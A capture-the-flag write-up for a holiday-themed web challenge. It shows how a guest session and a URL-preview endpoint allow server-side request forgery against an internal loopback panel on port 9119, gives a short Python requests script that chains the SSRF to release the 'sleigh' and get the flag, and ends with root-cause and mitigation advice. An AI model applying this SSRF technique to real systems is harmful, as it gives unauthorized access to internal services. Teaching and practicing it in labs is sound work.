# Operacion Nochebuena

**Category:** Web  
**Points:** 350  
**Difficulty:** hard  
**Date solved:** 2026-12-24  
**Connection:** http://chals.tropicalhunters.com:9019  

## Challenge statement

Chispa sneaks into the panel Krampus uses to run the sleigh's route, but from the public panel the real controls live elsewhere: an internal dispatch panel that cannot be seen or reached from outside. The public panel has one quirk, though: to render its route tiles it fetches images by itself, from whatever server it is told to. Get in as a guest, abuse that tile fetcher to reach the internal panel, release the sleigh, and finally learn who the famous 'temporary elf' really was. The service restarts itself every so often.

## Status

Solved. Full technical write-up below.

## Analysis

`GET /` returns a small JSON map of the public panel's own API:

```json
{"endpoints": ["POST /api/login",
               "GET  /api/rutas            (X-Token)",
               "GET  /api/preview?url=...  (X-Token) renderiza una tesela de ruta"]}
```

The server header is a hand-written Python service (`Server: panel-ruta
Python/3.12.15`), and a guest session is handed out for the asking:

```
POST /api/login {"usuario":"invitado","clave":"invitado"}
-> {"token":"2966...","mensaje":"sesion de invitado abierta"}
```

`GET /api/rutas` (with the `X-Token`) lists two route tiles hosted on
`tallerdesanta.lat` and, more importantly, states where the real control lives:

```json
{"control_trineo": {"nota": "El estado y el control del trineo los lleva el panel
 de despacho interno. Ese panel solo responde a peticiones hechas desde el propio
 servidor; desde fuera no se ve ni se alcanza."},
 "ayuda": "Usa /api/preview?url=<tesela> para renderizar cualquier tesela de la ruta."}
```

`GET /api/preview?url=...` is the tile renderer: the server fetches the URL the
client supplies and returns the body. That is a server-side request forgery
(SSRF) primitive, exactly the "make it fetch something it should not" the
statement hints at, and the obvious tool to reach a panel that "only answers
requests made from the server itself".

## Finding the internal target

The fetcher is not a wide-open SSRF: it enforces an allow-list, and the rejection
message itself leaks the one destination it does allow:

```
GET /api/preview?url=http://127.0.0.1/     -> 502
"...este despacho de teselas solo mantiene conexion con el panel interno del propio
 servidor (loopback, puerto 9119); los origenes externos quedan fuera de alcance."
```

So the fetcher only connects to the internal panel on loopback port `9119`. The
check is on host and port, not on the path, so the path (and query string) of the
forged URL is fully attacker-controlled. Pointing it at `127.0.0.1:9119`
(or `localhost:9119`; `[::1]:9119` is rejected, the allow-list is IPv4 loopback)
reaches the hidden service:

```
GET /api/preview?url=http://127.0.0.1:9119/
-> {"servicio":"despacho interno del trineo",
    "endpoints":["GET /api/interno/estado",
                 "GET /api/interno/trineo?liberar=<retenido>"]}
```

## Exploitation

Chain the SSRF through to the internal endpoints by putting the full internal URL,
path included, in the `url` parameter. First read the state to learn the id of
whoever is held:

```python
import requests, urllib.parse

base = "http://chals.tropicalhunters.com:9019"
tok = requests.post(f"{base}/api/login",
                    json={"usuario": "invitado", "clave": "invitado"}).json()["token"]
H = {"X-Token": tok}

def ssrf(internal_url):
    return requests.get(f"{base}/api/preview",
                        params={"url": internal_url}, headers=H).text

print(ssrf("http://127.0.0.1:9119/api/interno/estado"))
# {"trineo":"bloqueado por Krampus","santa":"retenido en la cabana de Buenavista",
#  "retenidos":["santa"]}

print(ssrf("http://127.0.0.1:9119/api/interno/trineo?liberar=santa"))
```

The `retenidos` list holds a single id, `santa`, which is exactly what the
`liberar` parameter expects. Releasing it unlocks the sleigh and returns the
flag together with the reveal:

```json
{"resultado": "Trineo desbloqueado. Santa liberado.",
 "revelacion": "El 'elfo.temporal' contratado para diciembre era Krampus disfrazado.",
 "flag": "TH{ssrf_a_la_api_interna_del_trineo_37}",
 "pieza": "Pieza 24/24: log"}
```

The "temporary elf" seen back in the forensics challenges turns out to have been
Krampus in disguise, and this is the 24th and last collectible piece.

## Flag

```
TH{ssrf_a_la_api_interna_del_trineo_37}
```

## Root cause and mitigation

The preview feature fetches a user-supplied URL server-side, which places the
request inside the trust boundary where the internal dispatch panel assumed
"only the server can reach me" was a sufficient access control. The host/port
allow-list was meant to contain the SSRF, but allowing loopback at all defeats
the purpose, since the sensitive service is itself on loopback, and leaking the
exact allowed port in the error message hands the attacker the target. Network
position is not authorization: the internal panel should require its own
credential rather than trusting the source of the connection. The public fetcher
should resolve and pin the destination, refuse loopback, link-local and private
ranges (re-checking after any redirect), and ideally only fetch from the known
tile origin instead of an arbitrary client-supplied URL.
